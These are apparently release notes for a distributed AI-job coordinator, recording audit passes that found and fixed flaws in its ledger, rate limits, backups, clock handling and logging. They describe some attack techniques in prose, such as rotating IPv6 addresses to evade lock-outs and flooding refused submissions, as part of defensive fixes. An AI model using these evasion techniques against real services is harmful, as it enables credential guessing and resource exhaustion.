Tested in software only. Twenty-second pass of the "code audit" item: **what happens when a tool is pointed at a backup instead of the live ledger?** Several tools write a record into the ledger they are given, and the coordinator's safety rules read it back later: "a copy of this period was shared" (so its hidden tests are never reused, `test-reuse-v2`), "this period was signed" (so nothing is filed into it, `ledger-clock-v1`), a revocation, a pause.

- **Shown before the fix** (in-process coordinator, old code): `ledger_copy export --db <backup>` made the copy and wrote its record into the *backup*, so the live coordinator accepted the same hidden test again (`200`, not `409`); `rewards report --sign --db <backup>` signed and recorded the signature in the backup (exit 0), so the live ledger never learned the period was signed; `workers revoke`, `enroll` and `incident pause` on a backup "worked" and changed nothing that mattered; a backup copied over the ledger by hand (`cp`, coordinator stopped) started without a word and a rig revoked after the backup logged in again (everything `backup restore` carries forward was skipped); and even an unsigned report on a backup opened it for writing, switched it to WAL mode and changed its sha256. The `ledger_copy` docstring already said "export from the live ledger, not from a backup", but nothing checked it.
- **The mark:** `app/ledger_role.py` uses SQLite's own header field `application_id` (4 bytes at offset 68; no table, query or layout fingerprint sees it): `0` = live (every older ledger is 0), `BNHB` = a backup made by `backup make`, `BNHR` = the ledger a restore moved aside. `of_file` reads it as plain bytes (no SQLite, no lock, no side file).
- **Writing refuses anything but live:** `Ledger(path)` checks the header bytes before taking the run lock or creating any file, and again with `PRAGMA application_id` before the WAL switch, then raises `NotLiveLedger` saying what the file is and what to do (`python -m app.backup restore`). Another program's SQLite file (any other id) is refused too. The coordinator, `workers`, `incident pause|resume`, `ledger_copy export` (`CopyError`) and `rewards report --sign` all go through this and print one line, exit 2.
- **Reading still works, and changes nothing:** read-only opens are allowed, and `rewards report` (unsigned) and `rewards verify --db` now open a backup read-only, so its sha256 stays the same; `review`, `vouches`, `incident status` and `backup check` (which now prints `ledger_role`) work as before.
- **Restore:** `backup make` marks the backup; `restore` clears the mark on the ledger it builds (so the restored ledger starts) and, after the restored ledger is in place, marks the one it moved aside (`replaced_marked` in the result; a warning if it couldn't). Going back to a replaced ledger is a restore with it as the backup. `backup check` accepts live, backup and replaced files and refuses another program's.
- **Proof:** `tests/test_ledger_role.py` (17 tests; 15 fail on the old code, the other 2 check `of_file` edge cases and that exported copies stay live): the hidden test reused after a copy from a backup; the export, the CLI, signing, `workers`/`incident` all refused with one line and the backup byte-for-byte unchanged with no side or lock file; an unsigned report on a backup gives the same `report_sha256` as the live ledger and changes nothing; a hand-copied backup refused at start while `restore` keeps the revocation; the second fence (header read through SQLite) on its own; marks after make, restore, a dead-disk restore, an unmarked older backup and a restore back to the replaced ledger; another program's file. One older test (`test_the_old_way_of_restoring_let_a_revoked_rig_back_in`) now shows the hand copy refused, and the old hole only with the mark cleared. Also run as real processes: the CLIs above, and `uvicorn` refusing to start on a hand-copied backup. 16 deliberate breakages, all caught. Run on Python 3.13 and 3.11.
- **Limits:** only files made by these tools are marked. A backup made with `cp` or another program (after stopping the coordinator), every backup made before 0.5.73, and a hand-made copy of the live ledger all look live. The mark says what a file *is*, not that it is the only live ledger: two live ledgers on two machines can't be told apart from inside. The coordinator's refusal at start is a Python traceback with the message at the bottom, like the ledger-format refusal.

## Implemented: one IPv6 network counts as one client (0.5.72, `client-prefix-v1`)

Tested in software only. Twenty-first pass of the "code audit" item: **what does a client with many addresses get from the request limits and the lock-out?** An IPv6 home or server connection is given a whole /64 block (about 18 billion billion addresses) and can use a new one for every request.

- **Shown before the fix** (a real uvicorn coordinator with `TRUSTED_PROXIES=127.0.0.1`, each request's `X-Forwarded-For` a new random address in `2001:db8:1:2::/64`, as a real proxy would report): **300 wrong operator tokens, all 300 checked** (`403`), none refused. From one address: 10 checked, 290 refused (`429`). The request bucket was dodged the same way. A direct IPv6 connection (no proxy) behaves the same; tested in-process, since this container has no IPv6.
- **And the table of clients got slow.** Clients were only forgotten once 10,000 were known, and then only those idle for 10 minutes, so each new address after that scanned the whole table while holding the lock every request waits for: 0.3 ms per new client at 10,000 known, 1.5 ms at 50,000, 3.5 ms at 100,000 (at most ~285 new clients a second for the whole coordinator), and memory grew by about 1 KB per address with no ceiling.
- **The fix, part 1: one network, one client.** `rate_limit.client_key` counts an IPv6 client under its block of `IPV6_CLIENT_PREFIX` bits (default 64, allowed 32-128; 128 = per full address as before), e.g. `2001:db8:1:2::/64`. IPv4, and IPv4 written as IPv6 (`::ffff:203.0.113.7`), stay per address; a zone id (`%eth0`) is dropped. Request bucket, failed-login lock-out, guess slots and the log's `client_tag` all use the block, and operator health names the block in `locked_out_clients`, which is what goes in a firewall rule.
- **The fix, part 2: a table that stays small and cheap.** Clients are kept in order of last use. Each new client looks at the two oldest entries and forgets any that is exactly like a new one (bucket full again, no failures in the window, no guess being checked), so forgetting never changes an answer. Constant work: 0.008-0.010 ms per new client at 10,000, 50,000 and 100,000 known. At most `RATE_LIMIT_MAX_CLIENTS` (default 50,000, allowed 1,000-10,000,000) entries; if it is full of clients that can't be forgotten yet (each with a recent wrong credential), new clients share one `(overflow)` bucket and lock-out. That fails closed: newcomers are slower, nobody gets extra guesses. Operator health shows `ipv6_client_prefix`, `tracked_clients`, `max_tracked_clients` and `since_start.overflow_requests`, and warns when the overflow was used.
- **Proof:** `tests/test_client_prefix.py` (18 tests; 17 fail on the old code, the 18th checks a used bucket is never forgotten, which the old code also got right): the grouping rule; the attack end to end through a proxy and on a direct IPv6 connection (10 checked, the rest `429`); one shared request bucket; the neighbouring /64 unaffected; `IPV6_CLIENT_PREFIX=128` restores per-address counting; operator health names the /64 and the log has one tag and no address; 30,000 new IPv4 clients in about 0.2 s with fewer than 600 kept (the old code: 12.6 s and all 30,000); failures and guesses in progress are never forgotten; the overflow bucket, its guess slots (also from 40 threads at once) and the health warning. Two older tests updated (the new `overflow_requests` count; the sweep replaces `_prune`). Run on Python 3.13 and 3.11. After the fix the same real-server run gives 10 checked and 290 refused.
- **Deliberate breakages:** 17, 16 caught. The one not caught, moving a client to the back of the table when it is used, changes only which entries a sweep looks at first, never what is counted (a kept entry is moved to the back by the sweep anyway).
- **Limits:** several rigs on one IPv6 /64 now share limits, as several rigs behind one IPv4 home router already did. Someone with many blocks (a provider may hand out a /56 or /48: 256 or 65,536 /64s) still gets a bucket and 10 guesses per block, the same as someone with that many IPv4 addresses; what makes guessing hopeless is the operator token itself (at least 24 characters; make it random). An attacker with many networks can fill the table with wrong guesses and push newcomers into the shared overflow bucket for up to `AUTH_FAILURE_WINDOW_SECONDS` (rigs already known carry on). Still in memory: a restart clears it all.

## Implemented: re-checks released after a random wait (0.5.71, `recheck-release-v1`)

Tested in software only. Twentieth pass of the "code audit" item, closing what 0.5.70 left open: **a re-check came out in the very second the result it re-checks was accepted.**

- **Shown before the fix** (in-process coordinator): a re-check is made inside the transaction that accepts the original, so its public `job_created` always had the original's `result_accepted` second, and both are public. Its signed deadline was that second plus the original's window (300 s for a job queued with the default `ttl_seconds`), so `expires_at - 300` named the second even without the job page. It could also be claimed at once, so the rig handed it knew it had been made moments ago.
- **Held:** `Ledger.submit(..., audit_release_at=, tiebreak_release_at=)` stores the new audit or tie-breaker with `jobs.release_at` set and writes only a private `recheck_held` event. A held job has no public `job_created`, `GET /v1/jobs/{id}` answers 404, it is left out of the public counts and of the operator's `queue.queued`, it can't be assigned or claimed, and it never expires (its life hasn't started). Only audits and tie-breakers can be held.
- **The wait:** `create_app` picks the release second with the secure rng, a whole number of seconds between `RECHECK_DELAY_MIN_SECONDS` and `RECHECK_DELAY_MAX_SECONDS` after the acceptance (60-600 when the coordinator starts normally; `Settings` built in code, as in tests and the in-process rehearsal, start at 0 = off; `RECHECK_DELAY_MAX_SECONDS=0` alone turns it off).
- **The release:** a timer thread started and stopped with the app (`RECHECK_RELEASE_TICK_SECONDS`, default 1) calls `app.state.release_held()`: a plain read first (`Ledger.next_release`), then `Ledger.release_due(now, prepare)` in one locked transaction: `created_at` = now, the public `job_created` at now, a new deadline = now + the same window, signed again with the current key, then a random auditor is picked as usual. Two processes can't release one job twice. Releasing inside a rig's request was rejected on purpose: it would put the release in the same second as that request's lease or accepted result, a new tell. Timer errors are logged and retried on the next tick.
- **Operator view:** `/v1/operator/health` shows `audits.waiting_for_release` (counted in `audits.open`) and `audits.release_overdue`, and warns when a held re-check is more than 60 s past its release time (the timer isn't running). `ledger.audits()` includes `release_at`.
- **Ledger format 2:** the `release_at` column and a partial index `jobs_held`. Format-1 code refuses a format-2 ledger, because it would hand held re-checks out at once. The upgrade is the usual single locked step.
- **Proof:** `tests/test_recheck_release.py` (14 tests, all fail on the old code): the leak with the hold off; held out of sight; released at its own second with a fresh, valid signature and deadline, then settles normally; the wait is random and inside the limits; no expiry while held, a warning when late, a full window after; tie-breakers held too; a period with a held re-check can't be shared yet; the ledger's own fences (never early, never claimable); the timer releases on its own, survives an error and stops with the app; settings defaults and limits. 15 deliberate breakages, all caught. A busy-network simulation (5 rigs, 800 AI jobs, audit rate 1; not committed, it takes 1.5 minutes): hold off, all 800 re-checks share their original's second; hold on, none do, and re-checks share a second with someone's result as often as ordinary jobs (14% each), with a median of 72 accepted results in the window a rig would have to guess from.
- **Limits:** a re-check now settles 1-10 minutes later. Prompts still repeat, so two colluding rigs can still match them (threat model #5). If the operator only ever queues work at fixed times, a job that appears in between is a hint. 60-600 s is a first guess for a small network; with very few results per hour the window holds few candidates.

## Implemented: no event ids on the public job page (0.5.70, `public-events-v1`)

Tested in software only. Nineteenth pass of the "code audit" item: **what can one rig, alone, learn about re-checks from pages anyone can read?** (Threat model #5 assumed it took two rigs comparing prompts.)

- **Shown before the fix** (in-process coordinator): `GET /v1/jobs/{id}` needs no login and listed every event with its `id`, which counts up across the whole ledger. A re-check is inserted in the same transaction that accepts the result it re-checks, so its `job_created` id is always the original's `result_accepted` id plus one. With six results accepted in the same second (so the time can't decide), the rig doing the re-check read its own page, paged through `GET /v1/ledger`, opened each listed job and found the original; the original's rig found its re-check the same way, so it could count how often its work is re-checked (its trust tier). Gaps in one job's ids also showed where private events (auditor or aimed-test assignment) were written.
- **The fix:** the public job page lists events as `job_id, worker_id, event, detail, at` only (`ledger.PUBLIC_EVENT_COLUMNS`), still in the real order (sorted by id inside SQLite, so two events in one second never swap), and the reply carries `public_rules: ["public-events-v1"]`. `ledger.events()` and the operator's views keep ids. No change to the ledger layout, the signed job or the worker.
- **Proof:** `tests/test_public_events.py` (8 tests): the attack is written once and run on the public pages (finds nothing) and on the operator's full event list (finds the pair both ways, so it's a real attack); every kind of job (work, re-check, tie-breaker, hidden test, aimed test) shows only the listed fields; no public reply (ledger, health, every job page) holds an `id` key anywhere; a rejected-then-requeued job's five events in one second come in the right order. 4 of the 8 fail on the old code. 9 deliberate breakages, 8 caught; the 9th (sorting by time instead of id) gives the same order today, because same-second ties stay in write order and ledger time never goes backwards (`ledger-clock-v1`).
- **Limits:** times are still to the second, and a re-check is still created in the second its original is accepted. The public ledger shows `accepted_at` and the job page shows `job_created`, so a rig can still look for a same-second match: with n rigs each finishing an AI job a minute, an ordinary job shares its second with another rig's result about 3% (2 rigs), 8% (5), 28% (20) of the time, a re-check every time. That's a strong hint in a small network. Fixed in 0.5.71 (`recheck-release-v1`, above).

## Implemented: a lease that lasts as long as the job may run (0.5.69, `lease-fit-v1`)

Tested in software only (a fake clock stands in for the run time; no model or GPU was used). Eighteenth pass of the "code audit" item: **can an honest rig finish an AI job before the coordinator gives up on it?**

- **Shown before the fix** (in-process coordinator, default settings): every lease was `LEASE_SECONDS` (60 s), but an `llm:generate` job may run for `timeout_s` up to 300 s, and the worker first re-hashes the model file. Three honest rigs in turn each took 61 s of a 120 s limit: all three got `409 job is not awaiting a result`, each was logged with a lease timeout, and the job ended `failed`. If another rig asked for work in the meantime, it got the job and the honest rig's result became `403` plus a `submission_wrong_worker` refusal, which reward reports count as a bad submission. Audits were hit the same way, so an honest auditor on a slow card looked like a rig dropping audits. A job (or hidden test) could also be queued with `ttl_seconds` 10 and `timeout_s` 300.
- **The rule:** `TaskExecutor.run_limit_seconds(payload)` (never raises) is the longest an honest worker may spend after claiming: for `llm:generate`, `timeout_s` (default 60) plus `MODEL_CHECK_SECONDS_PER_GIB` (30) per GiB of the pinned model file, rounded up; a payload that doesn't parse gets the longest limit (300 s). `demo:sha256` says 0 (near-instant). `tasks.lease_needed` adds `LEASE_GRACE_SECONDS` (30) for the network.
- **Claiming:** `Ledger.claim_next(..., lease_for=tasks.lease_needed)` leases for `max(LEASE_SECONDS, lease_needed)`, still never past the job's signed deadline. The ledger stays generic (no task knowledge; without `lease_for` it behaves as before). The `job leased` log line now says the lease length. No change to the ledger layout, the signed job or the worker.
- **Creating:** `POST /v1/jobs` and `POST /v1/challenges` refuse `ttl_seconds` shorter than `lease_needed` with `422` (the number needed and the rule; never the prompt), nothing stored. Audits and tie-breakers copy the original's window, which passed the check. The private pool's default `--ttl 600` covers the longest case (300 + 240 + 30 = 570).
- **Proof:** `tests/test_lease_fit.py` (32 tests, Python 3.13 and 3.11), including the old three-rig failure replayed, a slow honest rig with zero lease timeouts and zero bad submissions in its reward report, a silent rig still losing the job at the end of the fitted lease, and an auditor taking 100 s counted as `completed`. 26 of them fail on the old code. Five older tests let an `llm:generate` lease run out after 31 s; they now ask the ledger when the lease ends (`tests/auth_helpers.let_lease_run_out`), and one hidden test's ttl went from 60 to 300. 15 deliberate breakages all caught.
- **Limits:** a crashed rig now holds an AI job for up to its limit plus 30 s (at most about 9.5 minutes for an 8 GiB model with `timeout_s` 300) before another rig gets it. A job handed out again late in its life still gets only what is left of its deadline. 30 s per GiB is a guess for a slow disk; the real numbers come from the rig (Phase 3).

## Implemented: which version may open the ledger (0.5.68, `ledger-format-v1`)

Tested in software only, on this sandbox (no coordinator runs anywhere yet). Seventeenth pass of the "code audit" item: **what happens when the ledger and the code come from different versions?** That happens on every upgrade and every rollback.

- **Shown before the fix** (a ledger written by today's code, opened by older commits of this repo):
  - **Older code skipped newer rules, silently.** The coordinator from before aimed hidden tests (`974ff33`) gave a hidden test aimed at `wk-a` to `wk-b` and created a job during an incident pause; the one from before the pause (`3a9bef3`) created a job during the pause; the 0.5.65 code (`314d30b`) takes no "in use" lock, so `backup restore --yes` ran while it had the ledger open.
  - **Today's code did the same to a future ledger** (an unknown column, a higher number in the header): opened without a word.
  - **Two programs upgrading at once crashed:** a Phase 1 ledger opened by two processes at the same moment, 7 of 80 opens raised `duplicate column name` (each checked for missing columns, then both added the same one, outside any transaction).
  - **A restored ledger could fail to open:** it's left in SQLite's older journal mode, and with three programs starting together 1 of 60 opens raised `database is locked` on the switch to WAL (SQLite answers at once instead of waiting).
- **The format number:** `ledger_format.FORMAT` (now 1) is stored in the file header (`PRAGMA user_version`; 0 = from before this rule).
- **Newer ledgers are refused** with `LedgerTooNew` (which formats, and that the way back is restoring a pre-upgrade backup) by the coordinator, every operator tool, read-only checks, shared ledger copies (`untrusted`) and `app.backup check`/`restore`, before a byte changes (not even the WAL switch).
- **One-step upgrade:** `Ledger._upgrade` runs the schema, the column migrations, the indexes and the new number in one `BEGIN IMMEDIATE` transaction and reads the number again under the lock. A second program waits, then finds nothing to do; any error rolls everything back and releases the run lock. An existing ledger gets a `ledger_format_upgraded` event (from, to, rule, the server clock for people) at the newest time already in the ledger, so the clock rule holds. A brand-new ledger gets no event.
- **The WAL switch waits** and tries again for up to 10 s on `database is locked`.
- **Frozen layout:** `FINGERPRINTS` holds a sha256 of every table's columns and every index for each format. A test compares a fresh ledger with the current one, so a layout change without a new number fails CI with instructions. An upgraded Phase 1 ledger has exactly the fresh layout.
- **`python -m app.ledger_format check --db <ledger>`** (read-only): format, `can_open`, `will_upgrade`, `layout_matches`, past upgrades; exit 1 for a newer ledger. Operator health shows `ledger_format`; `app.backup check` prints it.
- **Proof:** `tests/test_ledger_format.py` (25 tests, Python 3.13 and 3.11), including step-by-step replays of the old "duplicate column name" and future-ledger cases and a real three-process upgrade race. After the fix: 0 of 120 opens failed (two programs, Phase 1 ledger), 0 of 90 (three programs, restored ledger). 16 deliberate breakages all caught.
- **Limits:** 0.5.67 and older don't read the number, so they would still open a newer ledger: never start an old version on a ledger. Going back means restoring a backup from before the upgrade; work since then is lost.

## Implemented: backing up and restoring the ledger (0.5.67, `backup-restore-v1`)

Tested in software only, on this sandbox (no coordinator runs anywhere yet). Sixteenth pass of the "code audit" item: **what happens when the ledger is restored from a backup?** Disks die and mistakes happen, so one day an older copy of the ledger will be put back. Until now there was no backup tool at all.

- **Shown before the fix** (old code; `tests/test_backup_restore.py` replays each):
  - **`cp` of the running ledger was empty.** SQLite keeps recent writes in the `-wal` side file until it folds them in; with the coordinator running, the main file alone had **no rigs and no jobs** in it, and opened without any error.
  - **SQLite's own backup was readable by everyone** (`0644`), and the ledger holds the answer to every hidden test (the coordinator then refused to start on it, `secret-file-v1`, but the copy had already been lying around).
  - **The obvious restore after a crash damaged the ledger.** A crash leaves `ledger.sqlite3-wal` behind; copying the backup over `ledger.sqlite3` and starting again made SQLite replay that old `-wal` into the backup: `database disk image is malformed`.
  - **A correct restore undid security decisions.** A rig revoked after the backup logged in again; an enrollment code used after the backup worked a second time (for anyone who had seen it); the records of shared ledger copies and signed reports were gone, so revealed hidden tests could be reused (`test-reuse-v2`) and new work could be filed inside a signed period (`ledger-clock-v1`). A pause for an incident was lifted too.
- **`python -m app.backup make --db <ledger> --out <file>`** takes a consistent snapshot while the coordinator keeps running (SQLite's backup API, which includes the `-wal`), writes it owner-only (`0600`, folder `0700`) as one self-contained file (no `-wal`), under a temporary name of its own first (`.<file>.<random>.partial`, locked while the run lives), checks it, then gives it its real name with a hard link, which never replaces a file, even one that appeared meanwhile (`backup-make-v2`, 0.5.131). Refuses a shared ledger copy as the source. Prints the sha256 and what is in it. Two runs to the same name at once: one backup, one plain refusal.
- **`python -m app.backup check <file>`** opens a backup without changing it: owner-only, a real SQLite file, `integrity_check` ok, and nothing but the ledger's own tables and indexes. A trigger, view, virtual table, extra table, extra column or unknown index is refused, because after a restore it would sit inside the live coordinator (a trigger could copy hidden-test answers somewhere public). A redacted ledger copy is refused too.
- **`python -m app.backup restore <file> --db <ledger>`** is a dry run: it changes nothing and prints what the restore would undo (jobs and results lost, per rig; rigs that must enroll again; signed reports that count results the backup doesn't have) and what it would carry forward. **With `--yes`:**
  - **only when nothing else has the ledger open.** Every program that opens the ledger for writing (the coordinator and the operator tools) now holds a shared lock on `<ledger>.lock` (`app/run_lock.py`); the restore needs the exclusive one, and while it holds it nothing can open the ledger for writing (`LedgerBusy`, with a plain message). The operating system drops the lock if a program crashes;
  - folds the old ledger's own `-wal` into it first, so no stale side file is left to be replayed into the restored one;
  - **carries forward** what must never be undone: revocations, the records of shared ledger copies and signed reports (with their original times, so the clock rule still holds) and a pause;
  - **cancels every enrollment code still unused in the backup** (some were used after it; make new ones);
  - writes a `ledger_restored` event (which backup by sha256, what was carried, what was lost);
  - moves the old ledger aside as `<ledger>.replaced-<time>` (owner-only, never deleted) and puts the restored one in its place in one step. Integrity and consistency are checked before the swap; any failure changes nothing (apart from folding the old ledger's `-wal` into it, which keeps its contents). A clock far behind the ledger is refused, like every other operator tool.
- **Proof:** `tests/test_backup_restore.py` (33 tests, Python 3.13 and 3.11). Four tests show the old ways failing (plain `cp` empty, SQLite's backup `0644`, a crash's `-wal` replayed into a copied-over backup: "malformed", a plain swap letting a revoked rig back in). One runs a real crash in a separate process. 17 deliberate breakages (backup not owner-only, left in WAL mode, plain file copy, schema check skipped, revocations / records / pause not carried, codes not cancelled, old `-wal` not folded in, coordinator or restore taking no lock, clock rule ignored, old ledger deleted, restore not written down, ledger copies or world-readable files accepted, rigs to re-enroll not listed) all caught.
- **Limits:** work accepted after the backup is gone from the restored ledger (the tool says how much, per rig, and keeps the replaced ledger so you can look). Rigs that enrolled after the backup must enroll again. If the ledger being replaced is lost too (dead disk), nothing can be carried forward: the tool warns, cancels unused codes, and you revoke again any rig you had revoked and check `reports/` for signed periods. The locks are advisory `flock` locks: same machine, Linux/macOS, not Windows or a network drive. A backup holds every secret the ledger does: keep it owner-only and encrypt it before it leaves the machine.

## Implemented: the coordinator on a full disk (0.5.66, `storage-full-v1`)

Tested in software, plus a real uvicorn server on a real 8 MB ext4 disk on this sandbox. Fifteenth pass of the "code audit" item: **what happens when the disk under the ledger fills up?** (Logs, backups and model files share that disk; a 4 GB model download is enough.)

- **Shown before the fix** (old code, real server, real full disk):
  - **Everything stopped, reads too.** Every request opens its own SQLite connection, and SQLite deletes the `-wal`/`-shm` side files when the last one closes. On a full disk the next request couldn't make them again: claims, results, `GET /v1/ledger`, the operator health page and `/health` all failed with `disk I/O error`.
  - **The log blamed the wrong thing.** `Ledger._tx` rolled back a transaction SQLite had already undone, so the error in the log was `cannot rollback - no transaction is active`, not the full disk.
  - **Rigs lost finished work.** A result got `500` (every other request a dropped connection), and the demo worker only retried `429`, so the result was thrown away and the job re-run later.
  - **No early warning:** operator health said `ok` until the last byte.
- **Reads keep working:** the ledger holds one idle connection for its whole life (`Ledger.close()` lets go). It is never queried and never holds a transaction, so it blocks no writer or checkpoint; it just keeps the side files. Same full disk afterwards: `/health` 200, operator health 200, writes `503`.
- **The real error is raised:** `_tx` only rolls back a transaction that is still open, ignores a rollback that fails too, and always re-raises the first error.
- **Room is kept for results** (`app/storage.py`): under `DISK_RESERVE_MB` (default 100; 0 = off) free on the ledger's disk, `POST /v1/jobs`, `POST /v1/challenges` and `POST /v1/enrollments` get `503`, `Retry-After: 300` and a plain reason, and write nothing. Claims, results, registering with a code already given and revoking carry on, so the queue drains instead of freezing. Once space is freed it carries on by itself.
- **Failed writes are a polite "try again later":** a SQLite "database or disk is full" or "disk I/O error" on any route is `503` with `Retry-After: 60` (the transaction was undone; nothing half-written), counted and logged as `storage write failed` with the error's type and code but not its text (it can hold file paths). Any other database error is still a real error.
- **Operator health** has a `storage` block (`free_mb`, `reserve_mb`, `warn_mb`, `ledger_mb`, `taking_new_work`, `failed_writes_since_start`, `new_work_refused_since_start`) and warns under `DISK_WARN_MB` (default 1000), under the reserve, after failed writes, when the free space can't be read and when the reserve is 0. Public `/health` says nothing about the disk (it would tell a stranger whether filling it is working).
- **The worker keeps its result:** `demo_worker.py` retries a submit after `503` (waits `Retry-After`, up to 5 tries; results are idempotent) and prints the coordinator's reason when a claim gets `503`. Claims are still only retried on `429`.
- **Proof:** `tests/test_storage_full.py` (41 tests, Python 3.13 and 3.11), 20 of them fail on the old code. Two run a coordinator in a separate process under a 16 KB file-size limit (`RLIMIT_FSIZE`, a real "can't write" condition that needs no root): with the idle connection reads are 200 and writes 503; without it even `/health` is 503. 17 deliberate breakages (no idle connection, old rollback, rollback error re-raised, reserve off by one, each of the three routes unguarded, I/O errors not counted as storage errors, failures not counted, worker not retrying, `taking_new_work` stuck on, warning off by one, free space read from the wrong folder, error text logged, every database error turned into 503, unreadable free space blocking work, reserve default 0) all caught.
- **Limits:** a disk filled by something else (logs, a model download) can still reach zero; then writes wait until someone frees space (nothing is lost or half-written, and rigs are told to come back). Nothing here deletes anything for you. Keeping model files on a different disk from the ledger avoids most of it.

## Implemented: the coordinator against its own clock (0.5.65, `ledger-clock-v1`)

Tested in software only, plus a real uvicorn server on this sandbox. Fourteenth pass of the "code audit" item: everything in the ledger is ordered by the server's clock (when a job was created, when a result was accepted, which reward period it falls in). **What happens when that clock moves?** NTP steps it, a VM is restored from a snapshot, a board with no clock battery boots in 1970, 2000 or at the time it last shut down.

- **Shown before the fix** (`app/ledger_clock.py` docstring has the details):
  - **Clock set back 3 minutes** after period 1 was closed, signed and shared as a ledger copy: the next result was accepted *inside* period 1. The rebuilt period-1 report no longer matched the signed one, and `ledger_copy compare` on the next copy reported a back-dated job and three back-dated events. An honest operator looked exactly like one rewriting history.
  - **Real uvicorn server, real clock:** started on a ledger whose newest entry was 48 days ahead of the server clock (a ledger made on a machine whose clock was ahead). It started without a word and wrote a new job 48 days *before* the existing one.
  - **Reboot with the clock at 2000-01-01:** it started; a job a crashed rig was holding stayed `leased` with 27 years left on the lease, so no other rig could ever take it.
- **Fix: time never goes backwards in the ledger.** The coordinator's time is `max(server clock, newest time already written)`, never decreasing, read under a lock. If the clock is set back, the coordinator holds its time until the clock catches up; it still follows the clock forwards (a board that booted on an old clock must catch up when NTP corrects it, or honest rigs' results would look like they came from the future).
- **Refuses to start far behind the ledger:** more than `CLOCK_BEHIND_LIMIT_SECONDS` (default 300, allowed 0 to 7 days) behind the newest recorded time is a wrong clock, not passing time. The message gives both times in UTC and says what to do (fix the clock: `timedatectl`, NTP; or raise the limit on purpose). Real uvicorn on the same 48-days-ahead ledger now refuses with that message. An empty ledger starts at any time.
- **"Newest recorded time"** (`Ledger.latest_time()`) reads events, job creation and updates, accepted results, rigs registered/seen/revoked and enrollment codes made/used (an empty-queue poll writes no event but updates the rig's `last_seen_at`; that counts too). Deadlines and expiry times don't count.
- **Signing a reward report is now recorded** (`reward_report_signed` event, operator-only: no job id, never on a public page; detail `since`, `until`, `report_sha256`), from the API (`sign=true`) and from `python -m app.rewards report --sign`. Before, a quiet ledger (newest job at T, report for [0, T+900) signed at T+1000) could take a restart at T+800 and write into the signed period, because nothing in the ledger said T+1000 had happened. Unsigned or refused reports, and reports on a shared copy, write nothing. A copy of a period never holds its own signing event (it is written at or after `until`); the next copy does.
- **Steps noticed while running:** each reading compares how far the server clock moved with how far `time.monotonic` (which nobody can set) moved; a gap of `CLOCK_STEP_WARN_SECONDS` (default 60) or more is a step: logged (`server clock stepped`), counted, and the last 10 shown. Operator health has a new `clock` block (`coordinator_time`, `server_clock`, `held_seconds`, `held_at_start_seconds`, `steps_seen`, `recent_steps`) and warnings while time is held, after a jump ahead and after a set-back.
- **The operator's own tools follow the same rule:** `app.incident pause|resume`, `app.workers enroll|revoke`, `app.ledger_copy export` and `app.rewards report --sign` write with `max(server clock, newest recorded time)` and refuse (exit 2, nothing written) on a clock more than the limit behind. Read-only views (`incident status`, `workers list`, unsigned reports) still work on a wrong clock.
- **Proof:** `tests/test_ledger_clock.py` (22 tests, Python 3.13 and 3.11). 17 of them fail on the old code (the other 5 test the new clock module on its own). 16 deliberate breakages (no hold, hold ignoring the ledger at start, limit off by one, no start check, start check fed nothing, API or CLI signature not recorded, events or `last_seen_at` left out of the newest time, set-backs not noticed, CLI tools on the raw clock, held warning off, test clocks seen as stepping), all caught. Five older CLI tests now pin the CLI clock to the tests' fake clock (their ledgers live in January 2027; the CLI used the real clock, which is exactly the case this refuses).
- **Limits:** it can't tell a wrong clock from a right one going *forwards*. If the clock jumps a day ahead for a moment, leases and deadlines inside that day expire (shown, not prevented: a rig then gets `410 job expired`), and once the clock is set back the coordinator holds its time until real time catches up (a day of standing still; the health page says so). Up to `CLOCK_BEHIND_LIMIT_SECONDS` of hold after a restart is allowed on purpose, so a small correction doesn't stop the coordinator. Keep NTP running on the server.

## Implemented: what one rig can make the coordinator write (0.5.64, `refusal-log-v1`)

Tested in software only, plus a real uvicorn server on this sandbox. Thirteenth pass of the "code audit" item: what can **one enrolled rig** make the coordinator store, and what does that cost everyone who reads it later?

- **Shown before the fix:** every refused submission added a row to the audit trail: a result for a job someone else already finished (`submission_conflict`), for a job leased to another rig (`submission_wrong_worker`), or with a receipt that doesn't match the job (`receipt_mismatch`; the receipt is checked before the lease, so this works on *any* job id, and job ids are public on the ledger pages). Rig `wk-b` sent 3,000 refused submissions at `wk-a`'s finished job: **3,000 rows, 180 bytes each**. At the default limit of 240 requests a minute that is **345,600 rows (about 62 MB) a day, forever**, from one address. With a day of them on `wk-a`'s job, the public `GET /v1/jobs/{id}` for that job was **54 MB and took 1.5 s** per request.
- **Also found:** every accepted result looks up the sending rig's audit record to pick its re-check rate, and that query read every result ever accepted (no index on `submissions.worker_id`): about 10 ms per result at 100,000 results, growing with the ledger.
- **Fix:** the same refusal (same job, same rig, same reason) is written **once** (`Ledger._refusal`, looked up through `events_by_job`, so it reads only that job's few events). Repeats are counted in memory per rig (`Ledger.repeated_refusals()`), shown on operator health as `repeated_refusals` (`since_start`, `warn_at`), with a warning once a rig reaches 100 repeats (`REFUSAL_REPEAT_WARN`): usually a worker stuck in a retry loop, possibly someone probing. Different rigs, jobs and reasons still each get their own row; a rig re-sending its own accepted result is unchanged (`200`, nothing written); a wrong answer on a leased job still uses up an attempt each time.
- **Public job trail capped in the database:** `GET /v1/jobs/{id}` now filters private events and caps the list inside SQLite (`MAX_JOB_EVENTS` 200, oldest first) and adds `events_total` and `events_limit`. With repeats no longer written a job has a handful; the cap is a second fence for ledgers written before this version.
- **New index** `submissions_by_worker(worker_id, audit_status)` (`WORKER_INDEXES`, added on start to older ledgers): the per-result lookup is now 0.2 ms at 100,000 results. Exported copies carry it; older copies without it still open; a copy with a different index under that name is refused, as before.
- **Same server, same flood, after:** 3,000 refused submissions wrote **2 rows** (one per reason) and the database file didn't grow. `GET /v1/jobs/{id}` on an old ledger already holding a day of rows: 0.1 s and a few KB instead of 1.5 s and 54 MB.
- **Reward reports:** `activity.bad_submissions` now counts different refusals, not repeats. The report format and scoring are unchanged, and reports rebuilt from older ledgers give the same numbers as before (the rows already written stay).
- **Proof:** `tests/test_refusal_log.py` (19 tests, Python 3.13 and 3.11), including 400 refused submissions over real connections to a real server (200 at the same moment, 200 one after another) writing exactly 2 rows, and SQLite's own query plans for the new lookups. 16 fail on the old code. 15 deliberate breakages (repeat check skipped, reason or rig or job ignored in the lookup, counter not counted, old write path back, cap or private-event filter removed, newest-first order, index not created, warning threshold off by one, ...), all caught.
- **Limits:** repeats are counted in memory only (a restart clears the count, not the rule). A rig can still write one row per job and reason (at most 5 per job), so one rig could add about as many rows as the ledger already has jobs, once; revoking it stops that. Logs on stdout still get one line per refused request (your host's log rotation handles those). Many addresses still get many request buckets (threat model #17).

